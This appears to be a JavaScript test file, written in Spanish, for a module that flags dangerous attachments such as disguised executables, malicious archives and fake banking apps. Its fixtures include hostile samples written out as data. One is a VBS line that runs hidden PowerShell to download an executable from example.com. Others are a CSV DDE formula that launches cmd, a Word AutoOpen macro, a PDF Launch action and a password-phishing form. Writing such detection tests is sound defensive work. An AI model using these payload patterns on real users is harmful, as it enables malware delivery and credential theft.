import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { describe, test } from 'node:test'
import { armarApk, armarDocx, armarExe, armarIso, armarPdf, armarRar, armarTar, armarXlsx, armarZip, unir } from '../../eval/armarArchivos.js'
import { inspeccionarArchivo, MOTIVO_APK_ARCHIVO } from './inspeccionArchivo.js'

const enBytes = (texto) => new TextEncoder().encode(texto)
const ver = (nombre, bytes, opciones) => inspeccionarArchivo({ nombre, bytes: typeof bytes === 'string' ? enBytes(bytes) : bytes }, opciones)
const ids = (leido) => leido.senales.map((senal) => senal.id)

describe('lo que hace daño sale en rojo', () => {
  const casos = {
    'el archivo de prueba de los antivirus': ['eicar.com', 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*', 'arc_eicar'],
    'un programa disfrazado de PDF': ['factura.pdf', armarExe(), 'arc_no_coincide'],
    'un programa con doble terminación': ['comprobante.pdf.exe', armarExe(), 'arc_doble_extension'],
    'un nombre dado vuelta': ['factura\u202efdp.exe', armarExe(), 'arc_al_reves'],
    'una app por fuera del Play Store': ['MODO.apk', armarApk({ paquete: 'com.falsa' }), 'arc_apk'],
    'una app con el nombre de un zip': ['MODO.zip', armarApk({ paquete: 'com.falsa' }), 'arc_apk'],
    'un acceso directo': ['factura.lnk', unir(Uint8Array.of(0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0), new Uint8Array(80)), 'arc_acceso'],
    'un zip con un programa': ['fotos.zip', armarZip([{ nombre: 'foto.jpg.exe', datos: armarExe() }]), 'arc_adentro_malo'],
    'un zip adentro de otro zip': ['fotos.zip', armarZip([{ nombre: 'b.zip', datos: armarZip([{ nombre: 'virus.scr', datos: armarExe() }]) }]), 'arc_adentro_malo'],
    'un rar con un programa': ['fotos.rar', armarRar([{ nombre: 'foto.scr' }]), 'arc_adentro_malo'],
    'un tar con un programa': ['fotos.tar', armarTar([{ nombre: 'foto.exe', datos: armarExe() }]), 'arc_adentro_malo'],
    'una imagen de disco con un programa': ['factura.iso', armarIso([{ nombre: 'FACTURA.EXE', datos: armarExe() }]), 'arc_adentro_malo'],
    'un documento con macros malas': ['factura.docm', armarDocx('Factura', { macros: 'Sub AutoOpen()\r\nShell "cmd /c calc"\r\nEnd Sub' }), 'arc_macros_malas'],
    'una página que pide la clave': ['banco.html', '<html><body>Banco Galicia<form action="https://x.example.com"><input type="password" name="clave"></form></body></html>', 'arc_pagina_clave'],
    'una lista de órdenes': ['factura.vbs', 'CreateObject("WScript.Shell").Run "powershell -w hidden iwr http://example.com/a.exe"', 'arc_script'],
    'una planilla de texto con una orden': ['datos.csv', 'nombre;total\n=cmd|\' /c calc\'!A1;1', 'arc_formula'],
    'un PDF que abre un programa': ['factura.pdf', armarPdf({ catalogo: '/OpenAction << /S /Launch /Win << /F (cmd.exe) >> >>' }), 'pdf_lanza'],
  }
  for (const [nombre, [archivo, bytes, esperada]] of Object.entries(casos)) {
    test(nombre, () => {
      const leido = ver(archivo, bytes)
      assert.ok(ids(leido).includes(esperada), ids(leido).join(', '))
      assert.equal(leido.nivel, 'rojo', `${archivo}: ${leido.puntuacion}`)
    })
  }
})

describe('lo común no asusta a nadie', () => {
  const foto = readFileSync(new URL('../../public/compartir.png', import.meta.url))
  const casos = {
    'una foto': ['foto.png', new Uint8Array(foto)],
    'un PDF': ['factura.pdf', armarPdf({ texto: 'Factura C\nTotal $ 85.000' })],
    'un documento': ['contrato.docx', armarDocx('Contrato')],
    'una planilla': ['gastos.xlsx', armarXlsx()],
    'un zip con fotos': ['fotos.zip', armarZip([{ nombre: 'a.png', datos: new Uint8Array(foto) }, { nombre: 'leeme.txt', datos: 'hola' }])],
    'una planilla de texto': ['lista.csv', 'nombre;saldo\nAna;-300\nBeto;=SUMA(B2:B3)'],
    'un texto': ['nota.txt', 'Comprar pan y leche'],
    'una página guardada': ['apunte.html', '<html><body><h1>Historia</h1></body></html>'],
    'un proyecto comprimido': ['proyecto.zip', armarZip([
      { nombre: 'app/package.json', datos: '{"name":"app"}' }, { nombre: 'app/index.html', datos: '<html></html>' },
      { nombre: 'app/README.md', datos: '# App' }, { nombre: 'app/main.js', datos: 'fetch("/api/datos").then(console.log)' },
    ])],
  }
  for (const [nombre, [archivo, bytes]] of Object.entries(casos)) {
    test(nombre, () => {
      const leido = ver(archivo, bytes)
      assert.equal(leido.nivel, 'verde', `${archivo}: ${ids(leido).join(', ')}`)
    })
  }
})

describe('lo que no se puede mirar no se da por bueno', () => {
  test('un zip con contraseña pide cuidado y muestra los nombres', () => {
    const leido = ver('factura.zip', armarZip([{ nombre: 'factura.pdf', datos: 'xxxxxxxxxxxxxxxx', cifrada: true, comprimir: false }]))
    assert.equal(leido.sinMirar, true)
    assert.equal(leido.nivel, 'amarillo')
    assert.deepEqual(leido.adentro.map((uno) => uno.nombre), ['factura.pdf'])
  })

  test('si adentro del zip con contraseña hay un programa, el nombre alcanza', () => {
    assert.equal(ver('factura.zip', armarZip([{ nombre: 'factura.exe', datos: 'xxxxxxxxxxxxxxxx', cifrada: true, comprimir: false }])).nivel, 'rojo')
  })

  test('un comprimido de 7-Zip queda en gris', () => {
    assert.equal(ver('cosas.7z', Uint8Array.of(0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c, 0, 4, 1, 2, 3)).nivel, 'gris')
  })
})

describe('según cómo llega', () => {
  test('un programa que bajaste vos es precaución; el que te mandan, peligro', () => {
    const instalador = armarExe({ firmado: true })
    assert.equal(ver('instalador.exe', instalador).nivel, 'amarillo')
    assert.equal(ver('instalador.exe', instalador, { contexto: 'correo' }).nivel, 'rojo')
  })

  test('sin el contenido, decide por el nombre', () => {
    assert.equal(inspeccionarArchivo({ nombre: 'factura.exe' }, { contexto: 'correo' }).nivel, 'rojo')
    assert.equal(inspeccionarArchivo({ nombre: 'MODO.apk' }, { contexto: 'correo' }).senales[0].texto, MOTIVO_APK_ARCHIVO)
    assert.equal(inspeccionarArchivo({ nombre: 'factura.pdf' }, { contexto: 'correo' }).puntuacion, 0)
  })
})

test('una app que lee los SMS y controla la pantalla explica por qué es peligrosa', () => {
  const leido = ver('BancoSeguro.apk', armarApk({ paquete: 'com.banco.falso', version: '2.0', permisos: ['android.permission.READ_SMS'], servicios: ['android.permission.BIND_ACCESSIBILITY_SERVICE'] }))
  assert.deepEqual(leido.app, { paquete: 'com.banco.falso', version: '2.0' })
  assert.ok(ids(leido).includes('arc_apk_accesibilidad'))
  assert.ok(ids(leido).includes('arc_apk_sms'))
})

test('cualquier basura termina sin fallar', () => {
  for (const nombre of ['a.pdf', 'a.docx', 'a.zip', 'a.exe', 'a.rtf', 'a.html', 'a.msg', 'a.iso', 'a.apk', 'a.lnk', 'a', '']) {
    for (const largo of [0, 1, 5, 40, 700]) {
      const bytes = Uint8Array.from({ length: largo }, (_, i) => (i * 73 + largo) & 0xff)
      assert.doesNotThrow(() => ver(nombre, bytes), `${nombre} ${largo}`)
    }
  }
  const cortados = [armarPdf(), armarDocx('x'), armarIso([{ nombre: 'A.EXE', datos: 'x' }]), armarRar([{ nombre: 'a.exe' }]), armarApk()]
  for (const entero of cortados) {
    for (const parte of [0.2, 0.5, 0.8, 0.95]) assert.doesNotThrow(() => ver('cortado', entero.subarray(0, Math.floor(entero.length * parte))))
  }
})
